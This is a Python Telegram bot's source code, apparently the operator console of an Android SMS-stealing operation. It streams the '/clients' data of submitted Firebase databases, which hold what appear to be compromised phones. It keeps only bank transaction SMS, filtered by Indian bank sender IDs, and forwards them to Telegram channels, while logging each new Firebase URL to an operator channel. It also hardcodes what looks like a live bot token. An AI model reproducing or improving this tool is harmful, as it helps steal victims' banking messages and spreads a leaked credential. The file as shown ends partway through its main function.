"""
╔══════════════════════════════════════════════╗
║   PREMIUM AUTO TOKEN BOT  v3.6 (FINAL)       ║
║   SSE Streaming · Multi-Firebase · Bank Only ║
║   Owner: 7949539794  |  Admin: 8897775081    ║
╚══════════════════════════════════════════════╝
pip install aiogram==3.17.0 aiohttp>=3.10.0 uvloop orjson
python bot.py
"""

import asyncio, json, os, time, logging, re, html
from datetime import datetime
from copy import deepcopy

import aiohttp
from aiohttp import web
from aiogram import Bot, Dispatcher, F, Router
from aiogram.types import (
    Message, ReplyKeyboardMarkup, KeyboardButton,
)
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage

try:
    import orjson as _json
    _ORJSON = True
except ImportError:
    _json = json
    _ORJSON = False

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("AutoToken")

# ══════════════════════════════════════════════
#  CONFIG
# ══════════════════════════════════════════════
BOT_TOKEN      = os.getenv("BOT_TOKEN", "8955004390:AAFrQcAJmfF1IDIc6YrAhtrhJCKVH5NSabs")
OWNER_ID       = 7949539794
ADMIN_ID       = 8897775081
OWNER_USERNAME = "@Aryan_babu99"
FB_LOG_CH      = -1004379319158
FORCE_CH_ID    = -1003223668976
FORCE_CH_LINK  = "https://t.me/CIPHER889988"
DATA_FILE      = "bot_data.json"

ADMINS = {OWNER_ID, ADMIN_ID}

# ══════════════════════════════════════════════
#  CUSTOM EMOJI IDs
# ══════════════════════════════════════════════
E_FIRE        = "6235628846855492222"
E_HEART       = "6147617184479711380"
E_HACKER      = "6235572922086331108"
E_BLACK_FLAME = "6235582469798630291"
E_HAND        = "6235717714023814969"
E_CALENDAR    = "6238042150324409739"
E_GREEN_CHECK = "6111493206690499107"
E_RED_BADGE   = "6147565374289220368"
E_MONEY   = "6235628846855492222"
E_PHONE   = "6235572922086331108"
E_GLOBE   = "6235582469798630291"
E_BELL    = "6235717714023814969"
E_GEAR    = "6238042150324409739"
E_CLOCK   = "6111493206690499107"
E_CHART   = "6147565374289220368"
E_TV      = "6147617184479711380"
E_DIAMOND = "6235628846855492222"
E_ROCKET  = "6235572922086331108"
E_BOLT    = "6235582469798630291"
E_CROSS   = "6235717714023814969"

def e(eid, fallback="🔥"):
    return f'<tg-emoji emoji-id="{eid}">{fallback}</tg-emoji>'

# ══════════════════════════════════════════════
#  BANK SENDER WHITELIST
# ══════════════════════════════════════════════
BANK_SENDERS = {
    # SBI
    "SBIBNK", "SBIPSG", "SBIINB", "SBINNN",
    # HDFC
    "HDFCBK", "HDFCBN",
    # ICICI
    "ICICIB", "ICICIBK", "ICICIT",
    # Axis
    "AXISBK", "AXIS",
    # Kotak
    "KOTAKB",
    # PNB
    "PNBSMS", "PNBBNK",
    # BoB
    "BOBTXN", "BOBMSG", "BARBSM",
    # Canara
    "CANBNK", "CNRBNK",
    # Indian Bank
    "INDBNK", "INDBKS",
    # UCO
    "UCOBNK",
    # IOB
    "IABORB", "IOBSMS",
    # Yes Bank
    "YESBNK", "YESBK",
    # IDFC First
    "IDFCFB", "IDFCBK",
    # Federal
    "FDRLBN", "FEDBK",
    # IndusInd
    "INDUSB",
    # Jana SFB
    "JANABN",
    # Paytm
    "PAYTM",
    # BoI
    "ABORBI", "BOISML",
    # DBS
    "DBSBNK",
    # Union Bank
    "UBISMS",
    # Central Bank
    "CENTBK",
    # South Indian Bank
    "SIBANK",
    # Karnataka Bank
    "KTKBNK",
    # Airtel Payments
    "AIRBNK",
    # Jio Payments
    "JIOBKS",
    # IPPB
    "IPPBNK",
    # OneCard
    "ONECRD",
    # Slice
    "SLICEP",
    # LazyPay
    "LAZPAY",
    # Jupiter
    "JUPBNK",
    # CRED
    "CREDCP",
    # Juspay
    "JUSBNK",
    # AU SFB
    "AUBANK", "AUBL",
    # Ujjivan
    "UJJIVAN",
    # Equitas
    "EQUITAS",
    # Suryoday
    "SURYODAY",
    # Utkarsh
    "UTKARSH",
    # ESAF
    "ESAF",
    # Capital SFB
    "CAPITAL",
    # Bhim
    "BHIMAP",
}

# ══════════════════════════════════════════════
#  STRONG BANK KEYWORDS (sirf transaction-specific)
# ══════════════════════════════════════════════
BANK_KW = re.compile(
    r"(?:debited|credited|withdrawn|deposited|"
    r"a/c|acct|account|"
    r"txn|transaction|"
    r"upi|imps|neft|rtgs|"
    r"available balance|avail bal|"
    r"spent|received|"
    r"balance is|bal is|bal\.?\s?rs)",
    re.I,
)

# ══════════════════════════════════════════════
#  OTP / PROMO / SCAM REJECT
# ══════════════════════════════════════════════
REJECT_KW = re.compile(
    r"(?:otp|one.?time|verification code|promo|cashback|offer|discount|"
    r"login|new login|shipped|delivered|order|bill due|statement|"
    r"congratulations|prize|free|win|claim|"
    r"challan|e.?challan|vehicle|rto|morTH|paynow|traffic|violation|"
    r"red light|jumping|fined|parivahan|vaahan|"
    r"check status|nxt.?gen|nxtpio|pages\.dev|bit\.ly|tinyurl|"
    r"traffic police|police|gj\d{2}|gj\d{2}[a-z]{2}\d{4})",
    re.I,
)

def extract_sender_id(frm: str) -> str:
    """AD-HDFCBK-S → HDFCBK, VM-SBIINB-T → SBIINB"""
    f = (frm or "").upper().strip()
    if "-" in f:
        parts = f.split("-")
        if len(parts[-1]) == 1 and parts[-1] in ("S", "T", "P", "G"):
            parts = parts[:-1]
        f = parts[-1] if parts else f
    return f.strip()

def is_bank_sms(frm: str, body: str) -> bool:
    if not body:
        return False
    sender = extract_sender_id(frm)
    body_l = body.lower()

    # 1. OTP / promo / scam reject (PEHLE)
    if REJECT_KW.search(body_l):
        return False

    # 2. Sender whitelist → BANK ✅ (primary)
    if sender in BANK_SENDERS:
        return True

    # 3. Fallback: body me strong bank keyword (sender empty/unknown ho to bhi)
    if BANK_KW.search(body):
        return True

    return False

# ══════════════════════════════════════════════
#  STORAGE
# ══════════════════════════════════════════════
_DEF = {
    "bot_on": True,
    "users": {},
    "fb_log_seen": [],
    "banned": [],
    "admins": [OWNER_ID, ADMIN_ID],
}

def load():
    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE) as f:
                d = json.load(f)
        except Exception as ex:
            log.error(f"load err: {ex}")
            return deepcopy(_DEF)
        for k, v in _DEF.items():
            d.setdefault(k, deepcopy(v))
        for a in (OWNER_ID, ADMIN_ID):
            if a not in d["admins"]:
                d["admins"].append(a)
        return d
    return deepcopy(_DEF)

_saving = False
_pending_save = False
_save_lock = asyncio.Lock()

def save(d):
    global _saving, _pending_save
    if _saving:
        _pending_save = True
        return
    _saving = True
    asyncio.create_task(_do_save(d))

async def _do_save(d):
    global _saving, _pending_save
    await asyncio.sleep(0.4)
    async with _save_lock:
        try:
            with open(DATA_FILE, "w") as f:
                json.dump(d, f, indent=2)
        except Exception as ex:
            log.error(f"save err: {ex}")
        _saving = False
        if _pending_save:
            _pending_save = False
            save(d)

def usr(uid, d):
    k = str(uid)
    if k not in d["users"]:
        d["users"][k] = {
            "firebases": [], "channels": [],
            "seen_msgs": {}, "username": "",
        }
    u = d["users"][k]
    u.setdefault("firebases", [])
    u.setdefault("channels", [])
    u.setdefault("seen_msgs", {})
    u.setdefault("username", "")
    return u

def is_admin(uid, d):
    return uid in ADMINS or uid in d.get("admins", [])

# ══════════════════════════════════════════════
#  SESSION
# ══════════════════════════════════════════════
_session = None

def get_session():
    global _session
    if _session is None or _session.closed:
        _session = aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(limit=0, ttl_dns_cache=300)
        )
    return _session

def norm_fb(url):
    u = url.strip().rstrip("/")
    if not u.startswith("http"):
        u = "https://" + u
    return u

async def fb_get(session, base, path, timeout=15):
    try:
        async with session.get(
            f"{base}{path}",
            timeout=aiohttp.ClientTimeout(total=timeout),
        ) as r:
            if r.status != 200:
                return {}
            d = await r.json(content_type=None)
            return d if isinstance(d, dict) else {}
    except Exception:
        return {}

def _dev_online(dd):
    if not isinstance(dd, dict):
        return False
    if dd.get("status") is True:
        return True
    if dd.get("isOnline") or dd.get("online"):
        return True
    if dd.get("status") in ("online", "active"):
        return True
    return False

# ══════════════════════════════════════════════
#  SSE STREAM
# ══════════════════════════════════════════════
_stream_tasks = {}

async def fb_stream_worker(bot, uid, fb_url, session):
    backoff = 5
    while True:
        try:
            url = f"{fb_url}/clients.json"
            headers = {"Accept": "text/event-stream"}
            async with session.get(
                url, headers=headers,
                timeout=aiohttp.ClientTimeout(total=None, sock_read=None, sock_connect=15),
            ) as resp:
                if resp.status != 200:
                    log.warning(f"[SSE] {fb_url} status={resp.status}")
                    await asyncio.sleep(backoff)
                    backoff = min(backoff * 2, 60)
                    continue
                backoff = 5
                log.info(f"[SSE] connected {fb_url} (uid={uid})")
                buf = ""
                async for raw in resp.content.iter_any():
                    try:
                        text = raw.decode("utf-8", errors="ignore")
                    except Exception:
                        continue
                    buf += text
                    while "\n\n" in buf:
                        chunk, buf = buf.split("\n\n", 1)
                        await handle_sse_chunk(bot, uid, fb_url, chunk)
        except asyncio.CancelledError:
            log.info(f"[SSE] stopped {fb_url}")
            return
        except Exception as ex:
            log.warning(f"[SSE] {fb_url} err: {type(ex).__name__} retry {backoff}s")
            await asyncio.sleep(backoff)
            backoff = min(backoff * 2, 60)

async def handle_sse_chunk(bot, uid, fb_url, chunk):
    data_lines = []
    for line in chunk.splitlines():
        if line.startswith("data:"):
            data_lines.append(line[5:].strip())
    if not data_lines:
        return
    raw = "\n".join(data_lines)
    if raw.strip() in ("null", ""):
        return
    try:
        payload = _json.loads(raw) if _ORJSON else json.loads(raw)
    except Exception:
        return
    if not isinstance(payload, dict):
        return
    path = payload.get("path", "/")
    data = payload.get("data")
    if not data:
        return
    if "message" in path.lower() or "sms" in path.lower():
        await process_message_event(bot, uid, fb_url, path, data)

async def process_message_event(bot, uid, fb_url, path, data):
    d = load()
    u = usr(uid, d)
    if not u["channels"]:
        return

    parts = [p for p in path.split("/") if p]
    dev_id = "unknown"
    store = "msg"
    if "clients" in parts:
        idx = parts.index("clients")
        if idx + 1 < len(parts):
            dev_id = parts[idx + 1]
        if idx + 2 < len(parts):
            store = parts[idx + 2]
    elif parts:
        dev_id = parts[0]
        if len(parts) > 1:
            store = parts[1]

    seen_key = f"{dev_id}:{store}"
    seen = u["seen_msgs"].setdefault(seen_key, {})

    msgs = {}
    if isinstance(data, dict):
        if any(k in data for k in ("body", "message", "text", "from", "timestamp")):
            mid = parts[-1] if len(parts) > 1 else str(int(time.time() * 1000))
            msgs[mid] = data
        else:
            msgs = data

    changed = False
    for mid, md in msgs.items():
        if not isinstance(md, dict):
            continue
        if mid in seen:
            continue
        seen[mid] = 1
        changed = True

        body = md.get("body") or md.get("message") or md.get("text") or ""
        frm  = str(
            md.get("from") or
            md.get("sender") or
            md.get("address") or
            md.get("originatingAddress") or
            md.get("senderId") or
            md.get("senderAddress") or
            ""
        )
        ts   = md.get("timestamp") or md.get("time") or md.get("date")

        if not is_bank_sms(frm, body):
            continue

        ts_str = "—"
        if ts:
            try:
                t = int(ts)
                if t > 1e12:
                    t //= 1000
                ts_str = datetime.fromtimestamp(t).strftime("%d/%m/%Y %H:%M:%S")
            except Exception:
                ts_str = str(ts)

        safe_body = html.escape(body)
        safe_frm  = html.escape(frm or "—")
        safe_dev  = html.escape(dev_id)
        safe_fb   = html.escape(fb_url)

        text = (
            f"{e(E_MONEY, '💰')} <b>BANK TRANSACTION</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_CLOCK, '🕐')} <b>Time</b> : {ts_str}\n"
            f"{e(E_PHONE, '📱')} <b>Device</b> : <code>{safe_dev}</code>\n"
            f"{e(E_GLOBE, '🌐')} <b>Firebase</b> : <code>{safe_fb}</code>\n"
            f"📨 <b>From</b> : <code>{safe_frm}</code>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_BOLT, '⚡')} <b>SMS</b> :\n<code>{safe_body}</code>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_DIAMOND, '💎')} <i>Auto Token Bot</i>"
        )

        for ch in u["channels"]:
            try:
                await bot.send_message(ch["id"], text, parse_mode="HTML")
                await asyncio.sleep(0.3)
            except Exception as ex:
                log.warning(f"channel {ch.get('id')} err: {ex}")

    if changed:
        if len(seen) > 3000:
            for k in list(seen.keys())[:1500]:
                seen.pop(k, None)
        save(d)

def ensure_stream(bot, uid, fb_url, session):
    key = (uid, fb_url)
    t = _stream_tasks.get(key)
    if t and not t.done():
        return
    _stream_tasks[key] = asyncio.create_task(
        fb_stream_worker(bot, uid, fb_url, session)
    )

def stop_stream(uid, fb_url):
    t = _stream_tasks.pop((uid, fb_url), None)
    if t and not t.done():
        t.cancel()

# ══════════════════════════════════════════════
#  STATES
# ══════════════════════════════════════════════
class S(StatesGroup):
    fb_input      = State()
    ch_input      = State()
    broadcast_msg = State()
    bcast_target  = State()

# ══════════════════════════════════════════════
#  KEYBOARDS
# ══════════════════════════════════════════════
def kb_main(uid, d):
    kb = [
        [KeyboardButton(text="🔥 Add Firebase"), KeyboardButton(text="📡 Add Channel")],
        [KeyboardButton(text="📋 My Firebase"), KeyboardButton(text="📺 My Channels")],
        [KeyboardButton(text="📊 Status"), KeyboardButton(text="❓ Help")],
    ]
    if is_admin(uid, d):
        kb.append([KeyboardButton(text="📢 Broadcast"), KeyboardButton(text="⚙️ Bot ON/OFF")])
    return ReplyKeyboardMarkup(keyboard=kb, resize_keyboard=True)

def kb_cancel():
    return ReplyKeyboardMarkup(
        keyboard=[[KeyboardButton(text="❌ Cancel")]], resize_keyboard=True
    )

# ══════════════════════════════════════════════
#  FORCE JOIN
# ══════════════════════════════════════════════
async def check_joined(bot, uid):
    if uid in ADMINS:
        return True
    try:
        m = await bot.get_chat_member(FORCE_CH_ID, uid)
        return m.status not in ("left", "kicked", "banned", "restricted")
    except Exception:
        return False

# ══════════════════════════════════════════════
#  RESOLVE CHAT
# ══════════════════════════════════════════════
async def resolve_chat(bot, text):
    text = text.strip()
    try:
        if text.lstrip("-").isdigit():
            c = await bot.get_chat(int(text))
            return c.id, c.title or str(c.id)
        if "t.me/" in text:
            slug = text.split("t.me/")[-1].split("/")[0]
            if slug.startswith("+") or slug == "joinchat":
                c = await bot.get_chat(text)
                return c.id, c.title or str(c.id)
            c = await bot.get_chat(f"@{slug}")
            return c.id, c.title or str(c.id)
        if not text.startswith("@"):
            text = f"@{text}"
        c = await bot.get_chat(text)
        return c.id, c.title or str(c.id)
    except Exception as ex:
        log.warning(f"resolve_chat err: {ex}")
        return None, None

# ══════════════════════════════════════════════
#  BROADCAST
# ══════════════════════════════════════════════
async def do_broadcast(bot, uid, msg, target):
    d = load()
    if not is_admin(uid, d):
        return

    user_ids = [int(k) for k in d["users"].keys()]
    channel_ids = []
    seen_ch = set()
    for uu in d["users"].values():
        for c in uu.get("channels", []):
            cid = c.get("id")
            if cid and cid not in seen_ch:
                seen_ch.add(cid)
                channel_ids.append(cid)

    if target == "users":
        targets = user_ids
    elif target == "channels":
        targets = channel_ids
    else:
        targets = user_ids + channel_ids

    sent = fail = 0
    for tid in targets:
        try:
            await msg.copy_to(tid)
            sent += 1
            await asyncio.sleep(0.05)
        except Exception:
            try:
                if msg.text:
                    await bot.send_message(tid, msg.text)
                    sent += 1
                else:
                    fail += 1
            except Exception:
                fail += 1

    try:
        await bot.send_message(
            uid,
            f"{e(E_GREEN_CHECK, '✅')} <b>BROADCAST DONE</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"✅ <b>Sent</b> : {sent}\n"
            f"❌ <b>Failed</b> : {fail}\n"
            f"🎯 <b>Target</b> : {target}",
            parse_mode="HTML",
        )
    except Exception:
        pass

# ══════════════════════════════════════════════
#  ROUTER
# ══════════════════════════════════════════════
R = Router()

@R.message(Command("start"))
async def cmd_start(msg: Message, state: FSMContext, bot: Bot):
    await state.clear()
    uid = msg.from_user.id
    d = load()

    if not d.get("bot_on", True) and not is_admin(uid, d):
        await msg.answer("🔴 Bot is currently OFF. Contact admin.")
        return
    if uid in d.get("banned", []):
        await msg.answer("🚫 You are banned.")
        return
    if not await check_joined(bot, uid):
        await msg.answer(
            "🔒 <b>ACCESS DENIED</b>\n\n"
            "Join our channel first:\n"
            f"👉 {FORCE_CH_LINK}\n\n"
            "Then /start again.",
            parse_mode="HTML",
        )
        return

    u = usr(uid, d)
    u["username"] = msg.from_user.username or ""
    save(d)

    await msg.answer(
        f"{e(E_DIAMOND, '💎')} <b>PREMIUM AUTO TOKEN BOT</b>\n"
        "━━━━━━━━━━━━━━━━━━━\n"
        f"👤 <b>User</b> : @{msg.from_user.username or uid}\n"
        f"{e(E_FIRE, '🔥')} <b>Firebase</b> : {len(u['firebases'])}\n"
        f"{e(E_TV, '📺')} <b>Channels</b> : {len(u['channels'])}\n"
        "━━━━━━━━━━━━━━━━━━━\n"
        f"{e(E_BOLT, '⚡')} Streaming Real-Time Monitor\n"
        f"{e(E_ROCKET, '🚀')} Powered by {OWNER_USERNAME}",
        parse_mode="HTML",
        reply_markup=kb_main(uid, d),
    )

@R.message(S.broadcast_msg)
async def bcast_any(msg: Message, state: FSMContext, bot: Bot):
    uid = msg.from_user.id
    d = load()
    if not is_admin(uid, d):
        return
    if msg.text and msg.text.strip() == "❌ Cancel":
        await state.clear()
        await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
        return
    data = await state.get_data()
    target = data.get("bcast_target", "both")
    await state.clear()
    await do_broadcast(bot, uid, msg, target)
    await msg.answer("✅ Broadcast finished.", reply_markup=kb_main(uid, d))

@R.message(F.text)
async def txt(msg: Message, state: FSMContext, bot: Bot):
    uid = msg.from_user.id
    text = msg.text.strip()
    d = load()
    u = usr(uid, d)
    st = await state.get_state()

    if not d.get("bot_on", True) and not is_admin(uid, d):
        await msg.answer("🔴 Bot is OFF.")
        return
    if uid in d.get("banned", []):
        await msg.answer("🚫 You are banned.")
        return
    if not is_admin(uid, d) and not await check_joined(bot, uid):
        await msg.answer(f"🔒 Join channel first: {FORCE_CH_LINK}")
        return

    if st == S.fb_input:
        if text == "❌ Cancel":
            await state.clear()
            await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
            return
        raw_urls = re.findall(r'https?://[\w\-\.]+', text)
        if not raw_urls:
            await msg.answer(
                "❌ No valid Firebase URL found.\nSend URL(s) or tap ❌ Cancel.",
                reply_markup=kb_cancel(),
            )
            return
        await state.clear()
        urls, seen_local = [], set()
        for u_raw in raw_urls:
            u_norm = norm_fb(u_raw)
            if u_norm not in seen_local:
                seen_local.add(u_norm)
                urls.append(u_norm)

        wait = await msg.answer(f"🔄 Checking {len(urls)} Firebase URL(s)...")
        session = get_session()
        from_user = msg.from_user.username or str(uid)
        now_str = datetime.now().strftime("%d/%m/%Y %H:%M")

        async def check_one(u_):
            devs = await fb_get(session, u_, "/clients.json")
            return u_, devs

        results = await asyncio.gather(*[check_one(u_) for u_ in urls], return_exceptions=True)
        valid, invalid = [], []

        for res in results:
            if isinstance(res, Exception):
                continue
            u_, devs = res
            if not devs or u_ in u["firebases"]:
                invalid.append(u_)
                continue
            u["firebases"].append(u_)
            online = sum(1 for v in devs.values() if _dev_online(v))
            total = len(devs)
            valid.append((u_, online, total))
            ensure_stream(bot, uid, u_, session)

            seen_log = d.get("fb_log_seen", [])
            if u_ not in seen_log:
                seen_log.append(u_)
                d["fb_log_seen"] = seen_log[-500:]
                try:
                    await bot.send_message(
                        FB_LOG_CH,
                        f"🔥 𝗡𝗘𝗪 𝗙𝗜𝗥𝗘𝗕𝗔𝗦𝗘\n\n"
                        f"𝗟𝗶𝗻𝗸 - {u_}\n\n"
                        f"𝗖𝗹𝗶𝗲𝗻𝘁𝘀 - {total}\n\n"
                        f"𝗙𝗿𝗼𝗺 - @{from_user}\n\n"
                        f"𝗗𝗮𝘁𝗲 - {now_str}",
                    )
                    await asyncio.sleep(0.3)
                except Exception as ex:
                    log.warning(f"FB_LOG err: {ex}")

        save(d)
        try:
            await wait.delete()
        except Exception:
            pass

        if valid:
            lines = [
                f"✅ <code>{html.escape(u_)}</code>\n   📱 {online} online / {total} total"
                for u_, online, total in valid
            ]
            await msg.answer(
                f"{e(E_GREEN_CHECK, '✅')} <b>FIREBASES CONNECTED</b>\n"
                "━━━━━━━━━━━━━━━━━━━\n"
                f"🔥 <b>Added</b> : {len(valid)}\n"
                f"❌ <b>Skipped</b> : {len(invalid)}\n"
                "━━━━━━━━━━━━━━━━━━━\n"
                + "\n".join(lines),
                parse_mode="HTML",
                reply_markup=kb_main(uid, d),
            )
        else:
            await msg.answer(
                f"❌ No valid Firebase added.\nSkipped: {len(invalid)}",
                reply_markup=kb_main(uid, d),
            )
        return

    if st == S.ch_input:
        if text == "❌ Cancel":
            await state.clear()
            await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
            return
        await state.clear()
        wait = await msg.answer("🔄 Fetching channel info...")
        cid, ctitle = await resolve_chat(bot, text)
        try:
            await wait.delete()
        except Exception:
            pass
        if cid is None:
            await msg.answer(
                "❌ Failed. Make sure:\n"
                "• Bot is admin in the channel\n"
                "• Link/username/ID is correct",
                reply_markup=kb_main(uid, d),
            )
            return
        if any(c["id"] == cid for c in u["channels"]):
            await msg.answer("⚠️ Channel already added.")
            return
        u["channels"].append({"id": cid, "title": ctitle})
        save(d)
        await msg.answer(
            f"{e(E_GREEN_CHECK, '✅')} <b>CHANNEL ADDED</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_TV, '📺')} <b>Title</b> : {html.escape(ctitle)}\n"
            f"🆔 <b>ID</b> : <code>{cid}</code>\n"
            "🟢 Bank transactions will be forwarded here.",
            parse_mode="HTML",
            reply_markup=kb_main(uid, d),
        )
        return

    if st == S.bcast_target:
        if not is_admin(uid, d):
            await state.clear()
            return
        if text == "❌ Cancel":
            await state.clear()
            await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
            return
        if text not in ("👤 Users", "📺 Channels", "🌐 Both"):
            await msg.answer(
                "❌ Invalid target. Select from buttons or ❌ Cancel.",
                reply_markup=ReplyKeyboardMarkup(
                    keyboard=[
                        [KeyboardButton(text="👤 Users")],
                        [KeyboardButton(text="📺 Channels")],
                        [KeyboardButton(text="🌐 Both")],
                        [KeyboardButton(text="❌ Cancel")],
                    ],
                    resize_keyboard=True,
                ),
            )
            return
        target = {"👤 Users": "users", "📺 Channels": "channels", "🌐 Both": "both"}[text]
        await state.clear()
        await msg.answer(
            "📢 <b>Send your broadcast message</b>\n"
            f"🎯 Target : <b>{target}</b>\n\n"
            "Koi bhi format — text, photo, video, forward, kuch bhi.",
            parse_mode="HTML",
            reply_markup=kb_cancel(),
        )
        await state.update_data(bcast_target=target)
        await state.set_state(S.broadcast_msg)
        return

    if text == "🔥 Add Firebase":
        await msg.answer(
            f"{e(E_FIRE, '🔥')} <b>ADD FIREBASE</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "Send your Realtime Database URL(s):\n\n"
            "<code>https://your-project.firebaseio.com</code>\n\n"
            "💡 Multiple URLs paste kar sakte ho (line-by-line).\n"
            "Sab auto-add ho jayenge.",
            parse_mode="HTML",
            reply_markup=kb_cancel(),
        )
        await state.set_state(S.fb_input)
        return

    if text == "📡 Add Channel":
        if not u["firebases"]:
            await msg.answer("⚠️ Add a Firebase first.")
            return
        await msg.answer(
            f"{e(E_BELL, '📢')} <b>ADD CHANNEL</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "Send one of:\n"
            "@username\n"
            "Numeric chat ID\n"
            "https://t.me/xxxx\n"
            "https://t.me/+xxxxx (private)\n\n"
            "🛡 Bot must be admin in that channel.",
            parse_mode="HTML",
            reply_markup=kb_cancel(),
        )
        await state.set_state(S.ch_input)
        return

    if text == "📋 My Firebase":
        if not u["firebases"]:
            await msg.answer("📭 No Firebase added yet.")
            return
        lines = [f"{i+1}. <code>{html.escape(u_)}</code>" for i, u_ in enumerate(u["firebases"])]
        await msg.answer(
            f"{e(E_FIRE, '🔥')} <b>MY FIREBASES</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            + "\n".join(lines) + "\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "🟢 All streams active (real-time)",
            parse_mode="HTML",
        )
        return

    if text == "📺 My Channels":
        if not u["channels"]:
            await msg.answer("📭 No channel added yet.")
            return
        lines = [
            f"{i+1}. <b>{html.escape(c['title'])}</b>\n   <code>{c['id']}</code>"
            for i, c in enumerate(u["channels"])
        ]
        await msg.answer(
            f"{e(E_TV, '📺')} <b>MY CHANNELS</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            + "\n".join(lines),
            parse_mode="HTML",
        )
        return

    if text == "📊 Status":
        session = get_session()
        total_devs = total_online = 0
        for fb in u["firebases"]:
            devs = await fb_get(session, fb, "/clients.json")
            total_devs += len(devs)
            total_online += sum(1 for v in devs.values() if _dev_online(v))
        await msg.answer(
            f"{e(E_CHART, '📊')} <b>SYSTEM STATUS</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_FIRE, '🔥')} <b>Firebases</b> : {len(u['firebases'])}\n"
            f"{e(E_TV, '📺')} <b>Channels</b> : {len(u['channels'])}\n"
            f"{e(E_PHONE, '📱')} <b>Devices</b> : {total_online} online / {total_devs} total\n"
            f"{e(E_BOLT, '⚡')} <b>Streams</b> : {len(_stream_tasks)}\n"
            "🟢 <b>Monitor</b> : Active",
            parse_mode="HTML",
        )
        return

    if text == "📢 Broadcast":
        if not is_admin(uid, d):
            return
        await msg.answer(
            f"{e(E_BELL, '📢')} <b>BROADCAST</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "Select target:",
            parse_mode="HTML",
            reply_markup=ReplyKeyboardMarkup(
                keyboard=[
                    [KeyboardButton(text="👤 Users")],
                    [KeyboardButton(text="📺 Channels")],
                    [KeyboardButton(text="🌐 Both")],
                    [KeyboardButton(text="❌ Cancel")],
                ],
                resize_keyboard=True,
            ),
        )
        await state.set_state(S.bcast_target)
        return

    if text == "⚙️ Bot ON/OFF":
        if not is_admin(uid, d):
            return
        d["bot_on"] = not d.get("bot_on", True)
        save(d)
        st_txt = "🟢 BOT IS NOW ON" if d["bot_on"] else "🔴 BOT IS NOW OFF"
        await msg.answer(st_txt, reply_markup=kb_main(uid, d))
        return

    if text == "❓ Help":
        await msg.answer(
            f"{e(E_DIAMOND, '💎')} <b>HELP</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "1️⃣ <b>Add Firebase</b> — URL(s) paste karo (multiple)\n"
            "2️⃣ <b>Add Channel</b> — @username / ID / t.me link\n"
            "3️⃣ <b>My Firebase</b> — list\n"
            "4️⃣ <b>My Channels</b> — channel list\n"
            "5️⃣ <b>Status</b> — live stats\n\n"
            f"{e(E_BOLT, '⚡')} <b>Features</b>\n"
            "• SSE Streaming (no polling)\n"
            "• Multi-Firebase bulk add\n"
            "• Bank SMS only (sender whitelist + strong keywords)\n"
            "• OTP/promo/scam auto reject\n"
            "• Instant channel forward\n\n"
            f"{e(E_ROCKET, '🚀')} Powered by {OWNER_USERNAME}",
            parse_mode="HTML",
        )
        return

    if text == "❌ Cancel":
        await state.clear()
        await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
        return

    if text.startswith("/addadmin"):
        if uid != OWNER_ID:
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /addadmin ID")
            return
        try:
            nid = int(parts[1])
            d.setdefault("admins", [])
            if nid not in d["admins"]:
                d["admins"].append(nid)
                save(d)
                await msg.answer(f"✅ Admin added: {nid}")
            else:
                await msg.answer("⚠️ Already admin.")
        except Exception:
            await msg.answer("❌ Invalid ID.")
        return

    if text.startswith("/ban"):
        if not is_admin(uid, d):
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /ban ID")
            return
        try:
            bid = int(parts[1])
            d.setdefault("banned", [])
            if bid not in d["banned"]:
                d["banned"].append(bid)
                save(d)
                await msg.answer(f"✅ Banned: {bid}")
        except Exception:
            await msg.answer("❌ Invalid ID.")
        return

    if text.startswith("/unban"):
        if not is_admin(uid, d):
            return
        parts = text.split()
        if len(parts) < 2:
            await msg.answer("Usage: /unban ID")
            return
        try:
            bid = int(parts[1])
            if bid in d.get("banned", []):
                d["banned"].remove(bid)
                save(d)
                await msg.answer(f"✅ Unbanned: {bid}")
        except Exception:
            await msg.answer("❌ Invalid ID.")
        return

    await msg.answer(
        "🤔 Samajh nahi aaya baby.\n\n"
        "Use the buttons below or /help:",
        reply_markup=kb_main(uid, d),
    )

# ══════════════════════════════════════════════
#  HEALTHCHECK SERVER
# ══════════════════════════════════════════════
async def health_server():
    async def health(request):
        return web.Response(text="ok")
    async def root(request):
        return web.Response(text="Auto Token Bot running")
    app = web.Application()
    app.router.add_get("/", root)
    app.router.add_get("/healthz", health)
    runner = web.AppRunner(app)
    await runner.setup()
    port = int(os.getenv("PORT", 8080))
    site = web.TCPSite(runner, "0.0.0.0", port)
    await site.start()
    log.info(f"🌐 Healthcheck server on 0.0.0.0:{port}")

# ══════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════
async def main():
    d = load()
    bot = Bot(token=BOT_TOKEN)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(R)
    me = await bot.get_me()
    log.info(f"✅ @{me.username} — PREMIUM AUTO TOKEN v3.6 STARTED")

    await bot.delete_webhook(drop_pending_updates=True)
    asyncio.create_task(health_server())

    session = get_session()
    for uid_str, uu in d["users"].items():
        try:
            uid = int(uid_str)
        except Exception:
            continue
        for fb_url in uu.get("firebases", []):
            ensure_stream(bot, uid, fb_url, session)
